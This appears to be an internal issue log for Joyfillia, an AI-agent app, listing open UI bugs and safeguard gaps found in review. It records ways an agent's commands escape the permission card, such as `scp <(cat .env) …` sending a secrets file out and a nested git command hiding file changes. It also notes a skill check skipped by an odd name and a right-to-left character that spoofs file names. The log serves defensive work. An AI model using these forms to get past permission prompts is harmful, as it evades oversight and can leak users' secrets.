## Found by review 401 in the check at use (2 January 2027; open, owner: brief 400)

- **On `main` since brief 368: a changed Library skill is read when it is asked for by an odd name** (`plugin:plain-words:.`): the check takes the name apart otherwise than the engine does, finds nothing, and lets the call go (`skill_use.py`, `_named_by`). By reading, not tried yet. Being closed in brief 400: the engine's own functions say which file a name leads to.
- **Skills reach a prompt by roads the check at use does not see** (the engine's own, as brief 380 says): a person's own `/name`, bundles and preloaded skills.
- **`skills_list` and the list of skills in an Agent's prompt show the name and description of every skill in a trusted folder,** also of one put there or changed after the start. Its words are refused, its description is read. Wants a brief: the list given to an Agent leaves out what the check would refuse.

## Found on the test app with 398 and 397 in it (2 January 2027; open, owner: the orchestrator)

- **Closing the Session you are reading lands on the engine's empty page** ("Drop a file path, a traceback…"), and the message says "Archived" where Joyfillia says "Closed". Closed by brief 402.
- **The test app starts only from PowerShell.** From Git Bash it refuses to start its engine, rightly (see "Joyfillia does not start when it is launched from a program that holds"). Cause, found at noon: Git's bash turns on the rights to back up and restore files where the window is an administrator's, every program it starts inherits them turned on, and with them a file is written into a folder that is closed. `D:\jf-r5\kit\clean-start.ps1 -Script <script>` turns them off first and works from any shell. Tests of closed folders, links and labels belong behind it too.
- **Under load only:** two tests of `use-composer-submit.send-then-close` went over their 30 seconds in a run of eleven files together (2 January, 05:40 to 07:00); alone 7 of 7 pass, on the old and the new code. Run it alone before judging.
- **Limit of brief 398's mend:** a Memory that says "the Owner" in another language, in look-alike letters of another alphabet, or by the Owner's first name does not get the sentence "the Owner did not write or correct this". It still stands in quotes after who noted it. Revisit: when Joyfillia speaks a second language.
- **The white preview page (brief 397, fault 1) is not reproduced:** 16 returns, all painted (from Home and the Brain, between two Sessions, after a restart, minimised, its file saved off screen). Not tried: the window covered by another, a Session with no page. When it is seen again, before closing the preview: `node cdp.mjs eval:397sum.js` in `D:\jf-r5\kit` takes the four measurements that name the cause.
- **Below about 640 px wide the whole window goes empty** (no side, bar or panel), though the app lets it go to 400. Found by 397; older than it: the engine folds away the pane our side and bar stand in. Being closed in brief 403.
- **An Agent that saves a line it was given copies Joyfillia's mark into the Memory's words.** Harmless to Agents since 193; the person still reads the copied mark in the Brain and in the note. The cause is at the saving end (`brain_remember`).
- **While the model's company is busy the Session shows the engine's sentence,** "Provider temporarily unavailable — retrying automatically in 5s (cycle 1/5); press Esc to stop". It should be in our words ("The model is busy. Trying again in 5 seconds."). Small brief.
- **The test app needs the development bundle:** after `desk190.ps1` (it ends with the release build) start it with `restart-here.ps1`, not `again.ps1`, or there is no port to test through.

## Found on the walk of stage 4 (2 January 2027, the real app, test data; open, owner: brief 405)

- **A prompt chosen in Quick actions starts a Session with the Workspace's first member,** though the person stands in a Session with another Agent (`prompts/usePromptActions.tsx`).
- **Files draws a name with a hidden sign as it pretends to be:** `invoice`, U+202E, `gpj.txt` shows as "invoicetxt.jpg". The cards already draw `[U+202E]`.
- **Joyfillia's own mark `.joyfillia-notes` is listed in Files.**
- **At Home, Quick actions finds no saved prompt and does not say why** (they belong to a Workspace).
- **A Workspace's badge is pink in "New Mission" and blue in the list** (Evening cakes, "E"). One Workspace, one colour. Small.

## Our other pages in a window under 640 px (2 January 2027, by reading, brief 403; open, owner: the orchestrator)

- The Brain runs off (a fixed column of 328 px); the Roadmap's five columns squeeze into each other; the Library's second column (280 px) squeezes the first; Settings and the Inbox wrap well at 600 and run off near 450; the rows of Loops get crowded. Not seen on the app yet.

## On `main` since 24 November 2026: a Mission's Task cannot write a file (found 2 January 2027 on the real app; open, owner: brief 406)

- **An Agent on a key at work on a Mission's Task is refused every write in its own Task's folder** ("that is Joyfillia's own settings or plugins"): the folder stands in the data folder, and the guard's list of places an Agent may write (brief 183) does not name it. The Task is given back, the Mission can only be stopped. A team's workers ("Split this into workers") are not touched: they work in copies of the Workspace's folder. Research, the Plan, the board and the words on screen all worked. Until 406 is in, a Mission whose Tasks write files does not finish.
- **Why no test saw it:** the tests of the guard and the tests of the board each pass alone; none took a Task's own folder from the board to the guard.
- **After 406:** the Mission's page shows a file's name and does not open it; an accepted Mission's files do not go into the Workspace's folder; an Agent can write in another Task's folder until brief 407. A Mission made before 406 stays refused: stop it and give it again.

## Named by 405's builder, and left (2 January 2027; open, owner: the orchestrator)

- **When a free model is busy the Session shows nothing:** the app's filter (`store/provider-wait.ts`) drops the engine's lines "the free model is busy, retrying…" and "Retrying in…". The others are in our words since `VERSION` 194. Small brief.
- **A guided Session from Quick actions, and "Start a Session with it" in the Library, still start with the Workspace's first member,** not with the Agent the person was with.

## Sends that still go with no card (2 January 2027; open, owner: brief 411)

- **What:** `scp <(cat .env) …`, `gh pr > >(tee log) create`, `git -C sub > >(tee log) push`, `scp <$(echo f) …`, ``curl <`echo f` -d @k …``: a bracket, a `$(…)` or a backtick behind an arrow cuts the command in two. `fish -c ls -c '…'`: only the first text is read (no `fish` on Windows). All on `main` since the start; found by reviews 399 and 410.
- **Beside it:** ``bash -c "bash -c \"git update-index --skip-worktree a.txt\""`` goes with no card, which hides a file's changes from the folder's history (review 410; with 411's slice on git's settings and history).
- **Spot it early:** a new form of arrow or bracket is tried at each place among the words, not only at the end.

## Seen on the real app with 194 (2 January 2027; open, owner: the orchestrator)

- **A conversation keeps the standing instructions of its first message** (the engine's own way, to read the cache). What can grow old in a chat that never ends: which Workspaces an Agent records into and reads (a Member added today is told in no chat of before), its colleagues by name, the hand-off to another program. The Brain's own rights are checked at every use, so nothing is opened by it: an Agent only does not know. What was new for Stella goes with each question since 194. To weigh: the same for "You record into …" when the Members change.
- **The cover over a conversation that is being changed says "Waking up default…"**, the engine's id, where the person calls that Agent Stella. It was not seen on a picture, only in the page's text. Small, with brief 405's other waits.
- **With the preview open in a window of 640 px the conversation is 100 px wide.** The preview should cover it, or the other way round. With the other narrow pages (brief 403).
- **Under about 500 px the Library has no room for its cards:** its two columns stay side by side, so "Add" cannot be pressed (found by 400's builder). With the narrow pages.
- **A Mission that is sent back says "The reviewer, default, said it needs changes"**: the engine's id where the person knows Stella. With "Waking up default…".
